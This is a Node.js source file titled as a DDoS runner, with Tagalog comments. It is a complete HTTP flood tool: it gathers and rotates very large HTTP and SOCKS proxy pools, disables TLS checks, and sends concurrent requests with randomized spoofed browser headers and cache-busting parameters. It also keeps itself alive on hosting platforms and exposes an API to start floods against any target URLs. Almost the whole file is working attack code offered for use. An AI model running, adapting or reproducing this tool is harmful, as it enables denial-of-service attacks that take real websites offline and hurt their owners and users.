'use strict';
/* ==================================================================
   DDoS runner v3 — huge-pool edition
   Pool = indexed array + position map  -> O(1) add / remove / pick
   Files: list.txt, list/*.txt, proxies/*.txt (streamed, batched)
   ================================================================== */

const express = require('express');
const fs = require('fs');
const path = require('path');
const readline = require('readline');
const tls = require('tls');
const { fetch, ProxyAgent, Agent } = require('undici');
const { SocksClient } = require('socks');

process.on('uncaughtException', (e) => console.error('UNCAUGHT:', e?.message || e));
process.on('unhandledRejection', (e) => console.error('UNHANDLED:', e?.message || e));

/* ---------------------------- CONFIG ---------------------------- */
const cfg = (v, d, min = 0) => {
  const n = Math.floor(Number(v));
  return Number.isFinite(n) && n >= min ? n : d;
};
const flag = (v, d = false) => (v === undefined ? d : ['1', 'true', 'yes', 'on'].includes(String(v).toLowerCase()));

const app = express();
const PORT = cfg(process.env.PORT, 3000, 1);

const ACTIVE_CONCURRENT = cfg(process.env.ACTIVE_CONCURRENT, 120, 1);
const SCAN_CONCURRENT = cfg(process.env.SCAN_CONCURRENT, 40, 1);
const PUMP_MS = cfg(process.env.PUMP_MS, 20, 5);
const SCAN_PAUSE_MS = cfg(process.env.SCAN_PAUSE_MS, 60, 0);
const TIMEOUT_MS = cfg(process.env.TIMEOUT_MS, 3500, 300);
const MAX_RPS = cfg(process.env.MAX_RPS, 0, 0);
const DRAIN_BYTES = cfg(process.env.DRAIN_BYTES, 6144, 0);
const METHOD = String(process.env.METHOD || 'GET').toUpperCase();
const CACHE_BUST = flag(process.env.CACHE_BUST, true);
const FOLLOW_REDIRECT = flag(process.env.FOLLOW_REDIRECT, false);
const ENABLE_H2 = flag(process.env.ENABLE_H2, false);
const MAX_ACTIVE_PROXIES = cfg(process.env.MAX_ACTIVE_PROXIES, 400, 0) || Infinity;
const MAX_PROXY_POOL = cfg(process.env.MAX_PROXY_POOL, 100000, 100);
const MAX_RETRIES_ON_LOST = cfg(process.env.RETRY, 2, 0);
const RETRY_GAP_MS = cfg(process.env.RETRY_GAP_MS, 120, 0);
const COOLDOWN_MS = cfg(process.env.COOLDOWN_MS, 3 * 60 * 1000, 1000);
const MAX_CACHED_AGENTS = cfg(process.env.MAX_CACHED_AGENTS, 400, 10);
const PROXY_REFRESH_MS = cfg(process.env.PROXY_REFRESH_MS, 15 * 60 * 1000, 30_000);
const RESCAN_FILES_MS = cfg(process.env.RESCAN_FILES_MS, 10 * 60 * 1000, 60_000);
const PRUNE_AFTER_FAILS = cfg(process.env.PRUNE_AFTER_FAILS, 6, 0); // 0 = huwag mag-prune
const SELF_PING_MS = cfg(process.env.SELF_PING_MS, 8 * 60 * 1000, 30_000);
const LOG_KEEP = cfg(process.env.LOG_KEEP, 25, 5);
const PICK_TRIES = cfg(process.env.PICK_TRIES, 128, 4);

const ALLOWED_METHODS = ['GET', 'POST', 'HEAD'];
const PROXY_FILES = ['list.txt'];
const PROXY_DIRS = ['list', 'proxies'];

/* --------------------------- HELPERS ---------------------------- */
const randInt = (a, b) => Math.floor(Math.random() * (b - a + 1)) + a;
const randItem = (a) => a[Math.floor(Math.random() * a.length)];
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const jitter = (ms) => ms + randInt(0, Math.max(1, ms >> 1));
const tick = () => new Promise((r) => setImmediate(r));

const UA_FAMILIES = [
  (v) => `Mozilla/5.0 (Linux; Android ${v.android}; ${v.device}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${v.chrome}.0.${v.build}.${v.patch} Mobile Safari/537.36`,
  (v) => `Mozilla/5.0 (iPhone; CPU iPhone OS ${v.ios} like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/${v.safari}.0 Mobile/15E148 Safari/604.1`,
  (v) => `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${v.chrome}.0.${v.build}.${v.patch} Safari/537.36`,
  (v) => `Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:${v.ff}.0) Gecko/20100101 Firefox/${v.ff}.0`,
  (v) => `Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${v.chrome}.0.${v.build}.${v.patch} Safari/537.36`,
  (v) => `Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${v.chrome}.0.${v.build}.${v.patch} Safari/537.36`,
];
const ANDROID_VERSIONS = ['12', '13', '14', '15', '16'];
const ANDROID_DEVICES = ['SM-S928B', 'SM-S918B', 'SM-A556B', 'Pixel 8 Pro', 'Pixel 9', 'CPH2581', '23127PN0CG'];
const IOS_VERSIONS = ['17_4', '17_5', '18_0', '18_1', '18_2'];
const SAFARI_VERSIONS = ['17', '18'];
const CHROME_VERSIONS = [126, 127, 128, 129, 130, 131];
const FIREFOX_VERSIONS = [129, 130, 131, 132];
const ACCEPT_LANGUAGES = ['en-US,en;q=0.9', 'en-GB,en;q=0.8', 'fil-PH,fil;q=0.9,en;q=0.8'];
const ENCODINGS = ['gzip, deflate, br', 'gzip, deflate', 'br, gzip'];

function pickUserAgent() {
  return randItem(UA_FAMILIES)({
    android: randItem(ANDROID_VERSIONS),
    device: randItem(ANDROID_DEVICES),
    ios: randItem(IOS_VERSIONS),
    safari: randItem(SAFARI_VERSIONS),
    chrome: randItem(CHROME_VERSIONS),
    ff: randItem(FIREFOX_VERSIONS),
    build: randInt(5800, 6700),
    patch: randInt(20, 220),
  });
}

/* ---------------------- POOL (indexed, O(1)) -------------------- */
const pool = [];
const poolPos = new Map();     // url -> index
const proxyState = new Map();  // url -> { fails, cooldownUntil, hits, ewma }

function stateOf(p) {
  let s = proxyState.get(p);
  if (!s) {
    s = { fails: 0, cooldownUntil: 0, hits: 0, ewma: 0 };
    proxyState.set(p, s);
  }
  return s;
}

function normalizeProxyEntry(raw) {
  const t = String(raw || '').trim();
  if (!t || t.startsWith('#') || t.startsWith('//')) return null;
  if (/^(https?|socks[45]):\/\//i.test(t)) return t;
  if (/^[a-z0-9+.-]+:\/\//i.test(t)) return null;
  const hp = t.match(/^([^\s:]+):(\d{2,5})$/);
  if (hp) return Number(hp[2]) === 1080 ? `socks5://${hp[1]}:${hp[2]}` : `http://${hp[1]}:${hp[2]}`;
  return null;
}

function poolAdd(url) {
  if (poolPos.has(url) || pool.length >= MAX_PROXY_POOL) return false;
  poolPos.set(url, pool.length);
  pool.push(url);
  stateOf(url);
  return true;
}

function poolRemoveAt(i) {
  const url = pool[i];
  if (url === undefined) return;
  const last = pool.pop();
  poolPos.delete(url);
  if (i < pool.length) {
    pool[i] = last;
    poolPos.set(last, i);
  }
}

function poolRemoveUrl(url) {
  const i = poolPos.get(url);
  if (i !== undefined) poolRemoveAt(i);
}

let scanCursor = 0;

/** Bounded-scan pick. Skips in-flight / working / cooling-down. */
function poolPick() {
  const now = Date.now();
  const size = pool.length;
  if (!size) return null;
  if (pool.length > PICK_TRIES) scanCursor = randInt(0, size - 1) | 0;

  for (let i = 0; i < Math.min(size, PICK_TRIES); i += 1) {
    scanCursor = (scanCursor + 1) % pool.length;
    const p = pool[scanCursor];
    if (!p || inFlight.has(p) || runner.working.has(p)) continue;
    if (stateOf(p).cooldownUntil > now) continue;
    return p;
  }
  return null;
}

function pruneDead() {
  if (!PRUNE_AFTER_FAILS) return 0;
  const now = Date.now();
  let n = 0;
  for (let i = pool.length - 1; i >= 0 && n < 5000; i -= 1) {
    const p = pool[i];
    if (!p || inFlight.has(p) || runner.working.has(p)) continue;
    const s = proxyState.get(p);
    if (s && s.fails >= PRUNE_AFTER_FAILS && s.cooldownUntil < now) {
      poolRemoveAt(i);
      proxyState.delete(p);
      dropAgent(p);
      n += 1;
    }
  }
  if (n) addLog(`PRUNE -${n} dead (pool ${pool.length})`);
  return n;
}

/* ------------------------ FILE LOADING -------------------------- */
const loadedFiles = new Set();
let loadCursor = 0;

function discoverProxyFiles() {
  const out = [];
  for (const f of PROXY_FILES) {
    const full = path.join(__dirname, f);
    if (fs.existsSync(full)) out.push(full);
  }
  for (const dir of PROXY_DIRS) {
    const full = path.join(__dirname, dir);
    if (!fs.existsSync(full)) continue;
    let names = [];
    try {
      names = fs.readdirSync(full, { withFileTypes: true });
    } catch {
      continue;
    }
    for (const e of names) {
      if (!e.isFile() || !/\.txt$/i.test(e.name)) continue;
      out.push(path.join(full, e.name));
    }
  }
  return out.sort();
}

async function ingestLines(lines, batch = 4000) {
  let buf = [];
  let added = 0;
  for (const line of lines) {
    const n = normalizeProxyEntry(line);
    if (n && poolAdd(n)) added += 1;
    buf.push(1);
    if (buf.length >= batch) {
      buf = [];
      await tick();
    }
  }
  return added;
}

async function loadProxyFile(file) {
  const key = path.basename(file) + ':' + fs.statSync(file).size;
  if (loadedFiles.has(key)) return 0;
  const stream = fs.createReadStream(file, { encoding: 'utf8' });
  const rl = readline.createInterface({ input: stream, crlfDelay: Infinity });
  const added = await ingestLines(rl);
  loadedFiles.add(key);
  return added;
}

async function loadAllProxyFiles(quiet = false) {
  const files = discoverProxyFiles();
  let total = 0;
  for (const f of files) {
    try {
      total += await loadProxyFile(f);
    } catch (e) {
      addLog(`FILE FAIL ${path.basename(f)} (${e?.message || e})`, true);
    }
  }
  if (total) {
    shuffleInPlace();
    addLog(`LOADED +${total} proxy (pool ${pool.length})${quiet ? '' : ' @boot'}`);
  }
  return total;
}

function shuffleInPlace() {
  for (let i = pool.length - 1; i > 0; i -= 1) {
    const j = Math.floor(Math.random() * (i + 1));
    [pool[i], pool[j]] = [pool[j], pool[i]];
    poolPos.set(pool[i], i);
    poolPos.set(pool[j], j);
  }
}

async function refreshRemoteProxies() {
  const sources = String(process.env.PROXY_SOURCES || '')
    .split(',')
    .map((s) => s.trim())
    .filter(Boolean);
  for (const src of sources) {
    try {
      const res = await fetch(src, { signal: AbortSignal.timeout(20000) });
      if (!res.ok) continue;
      const added = await ingestLines((await res.text()).split(/\r?\n/));
      if (added) addLog(`SOURCE +${added} (pool ${pool.length})`);
    } catch (e) {
      addLog(`SOURCE FAIL (${e?.message || 'ERR'})`, true);
    }
  }
}

/* ------------------------- DISPATCHERS -------------------------- */
const agentCache = new Map();
const inFlight = new Set();
const modeOf = (p) => (!p || p === 'DIRECT' ? 'DIRECT' : (String(p).match(/^(https?|socks[45]):/i) || ['HTTP'])[1].toUpperCase());
const short = (p) => String(p).replace(/^(https?|socks[45]):\/\//i, '');

function parseSocks(p) {
  const u = new URL(p);
  const proxy = { ipaddress: u.hostname, port: Number(u.port || 1080), type: u.protocol.startsWith('socks4') ? 4 : 5 };
  if (u.username) proxy.userId = decodeURIComponent(u.username);
  if (u.password) proxy.password = decodeURIComponent(u.password);
  return proxy;
}

function socksAgent(url, timeoutMs) {
  const proxy = parseSocks(url);
  return new Agent({
    keepAliveTimeout: 60_000,
    keepAliveMaxTimeout: 120_000,
    connections: 4,
    pipelining: 1,
    connect({ hostname, port, protocol }, cb) {
      SocksClient.createConnection({
        proxy,
        command: 'connect',
        destination: { host: hostname, port: Number(port || (protocol === 'https:' ? 443 : 80)) },
        timeout: Math.max(2000, timeoutMs),
      })
        .then((info) => {
          if (protocol !== 'https:') return cb(null, info.socket);
          const s = tls.connect({
            socket: info.socket,
            servername: hostname,
            rejectUnauthorized: false,
            ALPNProtocols: ENABLE_H2 ? ['h2', 'http/1.1'] : ['http/1.1'],
          });
          s.once('secureConnect', () => cb(null, s));
          s.once('error', (e) => {
            info.socket.destroy();
            cb(e);
          });
        })
        .catch((e) => cb(e || new Error('SOCKS_FAIL')));
    },
  });
}

function createDispatcher(p, timeoutMs = TIMEOUT_MS) {
  if (!p || p === 'DIRECT') return undefined;
  if (/^socks[45]:\/\//i.test(p)) return socksAgent(p, timeoutMs);
  const https = /^https:\/\//i.test(p);
  return new ProxyAgent({
    uri: p,
    keepAliveTimeout: 60_000,
    keepAliveMaxTimeout: 120_000,
    connections: 8,
    pipelining: 1,
    allowH2: ENABLE_H2,
    ...(https ? { requestTls: { rejectUnauthorized: false }, proxyTls: { rejectUnauthorized: false } } : {}),
  });
}

function closeDispatcher(d) {
  if (d && typeof d.close === 'function') d.close().catch(() => {});
}

function dropAgent(p) {
  const a = agentCache.get(p);
  if (a) {
    agentCache.delete(p);
    closeDispatcher(a);
  }
}

function pinnedAgent(p) {
  if (!p || p === 'DIRECT') return undefined;
  let a = agentCache.get(p);
  if (!a) {
    if (agentCache.size >= MAX_CACHED_AGENTS) dropAgent(agentCache.keys().next().value);
    a = createDispatcher(p);
    agentCache.set(p, a);
  }
  return a;
}

function withProto(p, proto) {
  try {
    const u = new URL(p);
    u.protocol = `${proto}:`;
    return u.toString();
  } catch {
    return null;
  }
}

function altProtos(p) {
  const cur = (String(p).match(/^(https?|socks[45]):/i) || [null, 'http'])[1].toLowerCase();
  const order = { https: ['http', 'socks5'], http: ['socks5', 'socks4'], socks5: ['socks4', 'http'], socks4: ['socks5', 'http'] }[cur] || [];
  const out = [];
  for (const proto of order) {
    const alt = withProto(p, proto);
    if (alt && alt !== p) out.push(alt);
    if (out.length >= 2) break;
  }
  return out;
}

/* --------------------------- RUNNER ----------------------------- */
const runner = {
  running: false,
  targets: String(process.env.TARGET_URL || '').split(',').map((s) => s.trim()).filter(Boolean),
  targetIdx: 0,
  publicUrl: process.env.RENDER_EXTERNAL_URL || process.env.PUBLIC_URL || '',
  activeWorkers: 0,
  scanWorkers: 0,
  workIdx: 0,
  pumpId: null,
  scanPauseUntil: 0,
  totalReq: 0,
  okReq: 0,
  failReq: 0,
  byStatus: Object.create(null),
  reqTimes: [],
  keepAlivePings: 0,
  working: new Map(),
  logs: [],
  errorLogs: [],
};

function addLog(text, isErr = false) {
  const time = new Date().toLocaleTimeString([], { hour: 'numeric', minute: '2-digit', second: '2-digit' });
  const entry = { line: `[${time}] ${text}`, isErr };
  const bucket = isErr ? runner.errorLogs : runner.logs;
  bucket.unshift(entry);
  if (bucket.length > LOG_KEEP) bucket.length = LOG_KEEP;
  console.log(entry.line);
}

const rps = () => {
  const cut = Date.now() - 5000;
  while (runner.reqTimes.length && runner.reqTimes[0] < cut) runner.reqTimes.shift();
  return +(runner.reqTimes.length / 5).toFixed(1);
};

function addWorking(p) {
  const s = stateOf(p);
  s.fails = 0;
  s.cooldownUntil = 0;
  s.hits += 1;
  if (runner.working.has(p)) {
    runner.working.get(p).lastOkAt = Date.now();
    return;
  }
  if (runner.working.size >= MAX_ACTIVE_PROXIES) {
    const oldest = runner.working.keys().next().value;
    runner.working.delete(oldest);
    dropAgent(oldest);
  }
  runner.working.set(p, { hits: 1, lastOkAt: Date.now(), addedAt: Date.now() });
}

function removeWorking(p, reason) {
  if (!runner.working.delete(p)) return;
  dropAgent(p);
  const s = stateOf(p);
  s.fails += 1;
  s.cooldownUntil = Date.now() + COOLDOWN_MS * Math.min(6, Math.max(1, s.fails));
  addLog(`DROP [${modeOf(p)}] // ${short(p)} -> ${reason || 'FAIL'}`, true);
}

function pickWorker() {
  const keys = Array.from(runner.working.keys()).filter((p) => !inFlight.has(p));
  if (!keys.length) return null;
  const p = keys[runner.workIdx % keys.length];
  runner.workIdx += 1;
  return p;
}

/* ------------------------- REQUEST ENGINE ----------------------- */
const hitUrl = (t) => {
  if (!CACHE_BUST) return t;
  try {
    const u = new URL(t);
    u.searchParams.set('_cb', Date.now().toString(36) + randInt(100, 999));
    return u.toString();
  } catch {
    return t;
  }
};
const targetOrigin = (t) => {
  try {
    return new URL(t).origin;
  } catch {
    return t;
  }
};

function reasonOf(e) {
  if (e?.name === 'AbortError' || e?.code === 'UND_ERR_ABORTED') return 'TIMEOUT';
  const code = e?.cause?.code || e?.code;
  if (code) return String(code).slice(0, 24);
  return String(e?.cause?.message || e?.message || 'LOST CONN').slice(0, 28);
}

async function drain(res) {
  if (!DRAIN_BYTES || !res.body) {
    res.body?.cancel?.().catch?.(() => {});
    return;
  }
  const reader = res.body.getReader();
  let read = 0;
  try {
    while (read < DRAIN_BYTES) {
      const { done, value } = await reader.read();
      if (done) break;
      read += value.byteLength;
    }
  } catch {
    /* ignore */
  } finally {
    reader.cancel().catch(() => {});
  }
}

async function hit(proxy, { cached = false } = {}) {
  const target = runner.targets[runner.targetIdx++ % runner.targets.length];
  const method = METHOD === 'RANDOM' ? randItem(ALLOWED_METHODS) : METHOD;
  const url = hitUrl(target);
  const origin = targetOrigin(target);

  const temp = cached ? undefined : createDispatcher(proxy);
  const dispatcher = cached ? pinnedAgent(proxy) : temp;
  const ac = new AbortController();
  const timer = setTimeout(() => ac.abort(), TIMEOUT_MS);
  const started = Date.now();

  runner.totalReq += 1;
  runner.reqTimes.push(started);

  const headers = {
    'User-Agent': pickUserAgent(),
    Accept: method === 'HEAD' ? '*/*' : 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
    'Accept-Language': randItem(ACCEPT_LANGUAGES),
    'Accept-Encoding': randItem(ENCODINGS),
    'Cache-Control': 'no-cache, no-store, must-revalidate',
    Pragma: 'no-cache',
    'Upgrade-Insecure-Requests': '1',
    'Sec-Fetch-Dest': method === 'HEAD' ? 'empty' : 'document',
    'Sec-Fetch-Mode': method === 'HEAD' ? 'no-cors' : 'navigate',
    'Sec-Fetch-Site': randItem(['none', 'same-origin', 'cross-site']),
    'Sec-Fetch-User': '?1',
    Origin: origin,
    Referer: Math.random() < 0.5 ? `${origin}/` : target,
    Connection: 'keep-alive',
  };

  let body;
  if (method === 'POST') {
    headers['Content-Type'] = randItem(['application/json', 'application/x-www-form-urlencoded']);
    body = headers['Content-Type'].startsWith('application/json')
      ? JSON.stringify({ t: Date.now(), n: Math.random() })
      : `t=${Date.now()}&n=${Math.random()}`;
  }

  try {
    const res = await fetch(url, { method, dispatcher, signal: ac.signal, headers, body, redirect: FOLLOW_REDIRECT ? 'follow' : 'manual' });
    await drain(res);
    const code = res.status;
    runner.byStatus[code] = (runner.byStatus[code] || 0) + 1;
    const ms = Date.now() - started;
    if (code >= 200 && code < 400) {
      runner.okReq += 1;
      return { ok: true, status: code, ms };
    }
    runner.failReq += 1;
    return { ok: false, reason: `HTTP ${code}`, ms };
  } catch (e) {
    runner.failReq += 1;
    return { ok: false, reason: reasonOf(e), ms: Date.now() - started };
  } finally {
    clearTimeout(timer);
    if (temp) closeDispatcher(temp);
  }
}

/* --------------------------- WORKERS ---------------------------- */
async function activeTask(proxy) {
  const mode = modeOf(proxy);
  try {
    const first = await hit(proxy, { cached: true });
    if (first.ok) {
      const s = stateOf(proxy);
      s.hits += 1;
      s.ewma = s.ewma ? s.ewma * 0.7 + first.ms * 0.3 : first.ms;
      const meta = runner.working.get(proxy);
      if (meta) meta.lastOkAt = Date.now();
      addLog(`${first.status} HIT [${mode}] // ${short(proxy)} ${first.ms}ms`);
      return;
    }
    for (let i = 1; i <= MAX_RETRIES_ON_LOST; i += 1) {
      if (!runner.running) return;
      addLog(`LOST [${mode}] // ${short(proxy)} (${first.reason}) -> RETRY ${i}/${MAX_RETRIES_ON_LOST}`, true);
      await sleep(jitter(RETRY_GAP_MS));
      const r = await hit(proxy, { cached: true });
      if (r.ok) {
        stateOf(proxy).hits += 1;
        const meta = runner.working.get(proxy);
        if (meta) meta.lastOkAt = Date.now();
        addLog(`${r.status} RECOVERED [${mode}] // ${short(proxy)}`);
        return;
      }
    }
    removeWorking(proxy, first.reason);
  } finally {
    inFlight.delete(proxy);
    runner.activeWorkers -= 1;
  }
}

async function scanTask(proxy) {
  try {
    let res = await hit(proxy);
    let use = proxy;
    if (!res.ok) {
      for (const alt of altProtos(proxy)) {
        if (!runner.running) return;
        const r = await hit(alt);
        if (r.ok) {
          res = r;
          use = alt;
          break;
        }
      }
    }
    if (res.ok) {
      if (!poolPos.has(use)) poolAdd(use);
      addWorking(use);
      pinnedAgent(use);
      addLog(`${res.status} OK [${modeOf(use)}] // ${short(use)} -> ACTIVE`);
    } else {
      const s = stateOf(proxy);
      s.fails += 1;
      s.cooldownUntil = Date.now() + Math.min(COOLDOWN_MS, 4000 * s.fails);
      addLog(`ERR [${modeOf(proxy)}] // ${short(proxy)} -> ${res.reason}`, true);
      if (PRUNE_AFTER_FAILS && s.fails >= PRUNE_AFTER_FAILS && s.cooldownUntil < Date.now()) {
        poolRemoveUrl(proxy);
        stateOf(proxy);
      }
    }
  } finally {
    inFlight.delete(proxy);
    runner.scanWorkers -= 1;
    runner.scanPauseUntil = Date.now() + SCAN_PAUSE_MS;
  }
}

/* ---------------------------- PUMPS ----------------------------- */
let tokens = 0;
let lastRefill = Date.now();

function takeToken() {
  if (!MAX_RPS) return true;
  const now = Date.now();
  tokens = Math.min(MAX_RPS, tokens + ((now - lastRefill) / 1000) * MAX_RPS);
  lastRefill = now;
  if (tokens < 1) return false;
  tokens -= 1;
  return true;
}

function pumpActive() {
  if (!runner.running) return;
  while (runner.activeWorkers < ACTIVE_CONCURRENT && runner.working.size > 0) {
    if (!takeToken()) break;
    const p = pickWorker();
    if (!p) break;
    inFlight.add(p);
    runner.activeWorkers += 1;
    activeTask(p);
  }
}

function pumpScan() {
  if (!runner.running || runner.working.size >= MAX_ACTIVE_PROXIES) return;
  if (Date.now() < runner.scanPauseUntil) return;
  while (runner.scanWorkers < SCAN_CONCURRENT) {
    if (!takeToken()) break;
    if (!pool.length) break;
    const p = poolPick();
    if (!p) break;
    inFlight.add(p);
    runner.scanWorkers += 1;
    scanTask(p);
  }
}

function pump() {
  try {
    pumpActive();
    pumpScan();
  } catch (e) {
    addLog(`PUMP ERROR // ${e?.message || e}`, true);
  }
}

/* ------------------------ SELF KEEP-ALIVE ----------------------- */
let keepAliveId = null;

async function pingSelf() {
  if (!runner.running) return;
  const base = runner.publicUrl || `http://127.0.0.1:${PORT}`;
  try {
    const r = await fetch(`${base.replace(/\/+$/, '')}/api/health`, { signal: AbortSignal.timeout(6000) });
    if (r.ok) runner.keepAlivePings += 1;
    await r.body?.cancel?.();
  } catch {
    /* transient */
  }
}

function startKeepAlive() {
  stopKeepAlive();
  pingSelf();
  keepAliveId = setInterval(pingSelf, SELF_PING_MS);
}
function stopKeepAlive() {
  if (keepAliveId) clearInterval(keepAliveId);
  keepAliveId = null;
}

/* -------------------------- LIFECYCLE --------------------------- */
function normalizeUrl(input) {
  let raw = String(input || '').trim();
  if (!raw) throw new Error('EMPTY');
  if (!/^https?:\/\//i.test(raw)) raw = `https://${raw}`;
  const u = new URL(raw);
  if (!['http:', 'https:'].includes(u.protocol)) throw new Error('PROTO');
  return u.toString();
}

function startLoop() {
  if (!pool.length) addLog('WARNING: pool walang laman — iscan/iload muna ang txt', true);
  stopLoop();
  runner.running = true;
  pump();
  runner.pumpId = setInterval(pump, PUMP_MS);
  startKeepAlive();
}

function stopLoop() {
  if (runner.pumpId) clearInterval(runner.pumpId);
  runner.pumpId = null;
  stopKeepAlive();
  runner.running = false;
}

/* ---------------------------- API ------------------------------- */
app.use(express.json({ limit: '8mb' }));
app.use(express.static(path.join(__dirname, 'public')));

app.get('/api/health', (_q, res) => res.json({ ok: true, running: runner.running, ts: Date.now() }));

app.get('/api/status', (_q, res) => {
  const now = Date.now();
  const pinned = Array.from(runner.working.entries()).map(([proxy, m]) => ({
    proxy,
    mode: modeOf(proxy),
    hits: m.hits,
    secSinceOk: Math.floor((now - m.lastOkAt) / 1000),
    ewmaMs: Math.round(stateOf(proxy).ewma),
  }));
  res.json({
    running: runner.running,
    targets: runner.targets,
    pool: pool.length,
    poolCap: MAX_PROXY_POOL,
    cooldown: Array.from(proxyState.values()).filter((s) => s.cooldownUntil > now).length,
    workingCount: pinned.length,
    activeWorkers: runner.activeWorkers,
    scanWorkers: runner.scanWorkers,
    totalReq: runner.totalReq,
    okReq: runner.okReq,
    failReq: runner.failReq,
    successRate: runner.totalReq ? +((runner.okReq / runner.totalReq) * 100).toFixed(1) : 0,
    rps: rps(),
    byStatus: runner.byStatus,
    keepAlivePings: runner.keepAlivePings,
    memMB: +(process.memoryUsage().rss / 1048576).toFixed(1),
    config: { ACTIVE_CONCURRENT, SCAN_CONCURRENT, TIMEOUT_MS, MAX_RPS, METHOD, CACHE_BUST, MAX_ACTIVE_PROXIES: MAX_ACTIVE_PROXIES === Infinity ? 0 : MAX_ACTIVE_PROXIES },
    pinned,
    logs: runner.logs,
    errorLogs: runner.errorLogs,
  });
});

app.post('/api/start', (req, res) => {
  try {
    const raw = req.body?.targetUrl;
    const list = Array.isArray(raw) ? raw : String(raw || '').split(',');
    const clean = list.map(normalizeUrl);
    if (!clean.length) throw new Error('EMPTY');
    runner.targets = clean;
    runner.targetIdx = 0;
    startLoop();
    res.json({ ok: true, running: true, targets: runner.targets });
  } catch {
    res.status(400).json({ error: 'Invalid website URL.' });
  }
});

app.post('/api/stop', (_q, res) => {
  stopLoop();
  res.json({ ok: true, running: runner.running });
});

app.post('/api/reload', async (_q, res) => {
  const added = await loadAllProxyFiles(true);
  res.json({ ok: true, added, pool: pool.length });
});

app.post('/api/prune', (_q, res) => res.json({ ok: true, removed: pruneDead(), pool: pool.length }));

app.post('/api/reset', (_q, res) => {
  runner.totalReq = 0;
  runner.okReq = 0;
  runner.failReq = 0;
  runner.byStatus = Object.create(null);
  runner.reqTimes = [];
  runner.keepAlivePings = 0;
  runner.working.clear();
  for (const a of agentCache.values()) closeDispatcher(a);
  agentCache.clear();
  for (const s of proxyState.values()) {
    s.fails = 0;
    s.cooldownUntil = 0;
  }
  runner.logs = [];
  runner.errorLogs = [];
  res.json({ ok: true });
});

app.get('/api/proxies', (q, res) => {
  const start = Math.max(0, Number(q.query.start) || 0);
  const take = Math.min(500, Math.max(1, Number(q.query.limit) || 100));
  res.json({ count: pool.length, start, list: pool.slice(start, start + take) });
});

app.post('/api/proxies', async (req, res) => {
  const text = Array.isArray(req.body?.list) ? req.body.list.join('\n') : String(req.body?.list || '');
  const added = await ingestLines(text.split(/\r?\n/));
  res.json({ ok: true, added, pool: pool.length });
});

/* ---------------------------- BOOT ------------------------------ */
(async () => {
  await loadAllProxyFiles();
  refreshRemoteProxies();
  setInterval(refreshRemoteProxies, PROXY_REFRESH_MS);
  setInterval(() => loadAllProxyFiles(true), RESCAN_FILES_MS);
  setInterval(pruneDead, 60_000);

  const server = app.listen(PORT, () => {
    console.log(`listening :${PORT} | pool=${pool.length} | conc=${ACTIVE_CONCURRENT}/${SCAN_CONCURRENT}`);
    if (!pool.length) addLog('POOL EMPTY — lagay ng proxies sa list.txt / list/ / proxies/', true);
    if (runner.targets.length) {
      addLog(`AUTOSTART -> ${runner.targets.join(', ')}`);
      startLoop();
    }
  });

  const shutdown = () => {
    stopLoop();
    server.close(() => process.exit(0));
    setTimeout(() => process.exit(0), 5000);
  };
  process.on('SIGTERM', shutdown);
  process.on('SIGINT', shutdown);
})();